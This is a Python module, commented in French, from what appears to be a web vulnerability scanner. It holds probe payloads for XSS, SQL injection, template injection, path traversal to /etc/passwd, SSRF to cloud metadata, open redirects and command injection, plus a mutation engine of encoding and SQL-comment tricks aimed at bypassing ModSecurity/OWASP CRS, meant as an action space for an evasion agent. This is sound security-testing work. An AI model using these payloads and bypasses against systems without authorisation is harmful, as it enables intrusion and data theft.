"""Bibliothèque de payloads web + moteur de mutation (évasion WAF).

Deux rôles :

1. Fournir des payloads de détection *non destructifs* par classe de vuln
   (sqli, xss, ssti, lfi, open_redirect, ssrf, cmdi) — des marqueurs/sondes,
   jamais des exploits prêts à l'emploi.
2. Générer des **variantes d'évasion** via des tactiques de transformation
   (encodage URL/double, casse, commentaires SQL, espaces alternatifs…),
   exactement les techniques qui contournent ModSecurity/OWASP CRS.

Ce moteur est déterministe et sans réseau. Il est conçu pour devenir plus tard
l'**espace d'action** d'un agent RL d'évasion WAF (action = combinaison de
tactiques) — sans jamais coupler le cœur RL réseau existant.
"""

from __future__ import annotations

from dataclasses import dataclass
from typing import Callable
from urllib.parse import quote

# Marqueur unique réfléchi, pour détecter XSS/réflexion sans charge active.
REFLECT_MARKER = "nz0y1R3FL"

# Payloads de SONDE par classe (détection, pas exploitation).
BASE_PAYLOADS: dict[str, list[str]] = {
    "xss": [f"<svg/onload=alert({REFLECT_MARKER})>", f"\"'><b>{REFLECT_MARKER}</b>"],
    "sqli": ["' OR '1'='1", "1' AND SLEEP(0)-- -", "' UNION SELECT NULL-- -"],
    "ssti": ["${7*7}", "{{7*7}}", "#{7*7}"],
    "lfi": ["../../../../etc/passwd", "..%2f..%2f..%2fetc%2fpasswd"],
    "open_redirect": ["//evil.example", "https://evil.example"],
    "ssrf": ["http://169.254.169.254/latest/meta-data/", "http://OAST"],
    "cmdi": [";id", "|id", "$(id)"],
}

# Signatures de réponse trahissant une vuln (erreurs SQL, motifs SSTI, etc.).
SQL_ERRORS = (
    "you have an error in your sql syntax", "warning: mysql", "unclosed quotation mark",
    "pg_query", "sqlite3.operationalerror", "ora-01756", "odbc sql server driver",
)
SSTI_PROOF = ("49",)  # 7*7 évalué
LFI_PROOF = ("root:x:0:0:", "daemon:x:")


# ── tactiques de mutation (str -> str) ───────────────────────────────────────
def _url(s: str) -> str:
    return quote(s, safe="")


def _double_url(s: str) -> str:
    return quote(quote(s, safe=""), safe="")


def _case(s: str) -> str:
    # Alternance déterministe de la casse (contourne les filtres mot-clé naïfs).
    out = []
    for i, ch in enumerate(s):
        out.append(ch.upper() if i % 2 == 0 else ch.lower())
    return "".join(out)


def _comment_sql(s: str) -> str:
    # Insère des commentaires inline à la place des espaces (CRS bypass).
    return s.replace(" ", "/**/")


def _ws_tab(s: str) -> str:
    return s.replace(" ", "%09")


def _ws_newline(s: str) -> str:
    return s.replace(" ", "%0a")


def _plus_space(s: str) -> str:
    return s.replace(" ", "+")


def _concat_char(s: str) -> str:
    # Remplace un mot-clé fréquent par une forme équivalente fragmentée.
    return s.replace("SELECT", "SE/**/LECT").replace("select", "se/**/lect") \
            .replace("UNION", "UN/**/ION").replace("union", "un/**/ion")


TACTICS: dict[str, Callable[[str], str]] = {
    "url": _url,
    "double_url": _double_url,
    "case": _case,
    "comment_sql": _comment_sql,
    "ws_tab": _ws_tab,
    "ws_newline": _ws_newline,
    "plus_space": _plus_space,
    "concat_char": _concat_char,
}

# Ordre de l'espace d'action (stable) — réutilisable par un futur agent RL.
TACTIC_ORDER = ["url", "double_url", "case", "comment_sql", "ws_tab",
                "ws_newline", "plus_space", "concat_char"]

# Combinaisons à 2 tactiques les plus utiles (bornées pour rester raisonnable).
_COMBOS = [
    ("case", "comment_sql"), ("case", "url"), ("comment_sql", "ws_tab"),
    ("concat_char", "case"), ("url", "ws_tab"),
]


def evasion_action_space() -> list[tuple[str, ...]]:
    """Espace d'action d'évasion WAF (ordre stable) : payload nu, puis chaque
    tactique simple, puis les combinaisons. L'indice sert d'action à l'agent RL
    d'évasion WAF (``web.waf_rl``) — distinct et indépendant du cœur RL réseau."""
    return [()] + [(t,) for t in TACTIC_ORDER] + list(_COMBOS)


@dataclass
class PayloadVariant:
    klass: str
    base: str
    tactics: tuple[str, ...]
    value: str


def mutate(payload: str, tactics: tuple[str, ...]) -> str:
    """Applique une séquence de tactiques (déterministe, ordre respecté)."""
    out = payload
    for t in tactics:
        fn = TACTICS.get(t)
        if fn:
            out = fn(out)
    return out


def variants(klass: str, base: str | None = None, max_variants: int = 24) -> list[PayloadVariant]:
    """Énumère des variantes d'évasion pour une classe (ou un payload donné).

    Renvoie : le payload nu, puis une tactique simple chacune, puis quelques
    combinaisons à deux tactiques — dédupliqué et borné. C'est l'ensemble de
    candidats dans lequel un agent d'évasion WAF piochera."""
    bases = [base] if base else BASE_PAYLOADS.get(klass, [])
    seen: set[str] = set()
    out: list[PayloadVariant] = []

    def _add(b: str, tac: tuple[str, ...]):
        val = mutate(b, tac)
        if val in seen:
            return
        seen.add(val)
        out.append(PayloadVariant(klass=klass, base=b, tactics=tac, value=val))

    for b in bases:
        for tac in evasion_action_space():
            _add(b, tac)
        if len(out) >= max_variants:
            break
    return out[:max_variants]
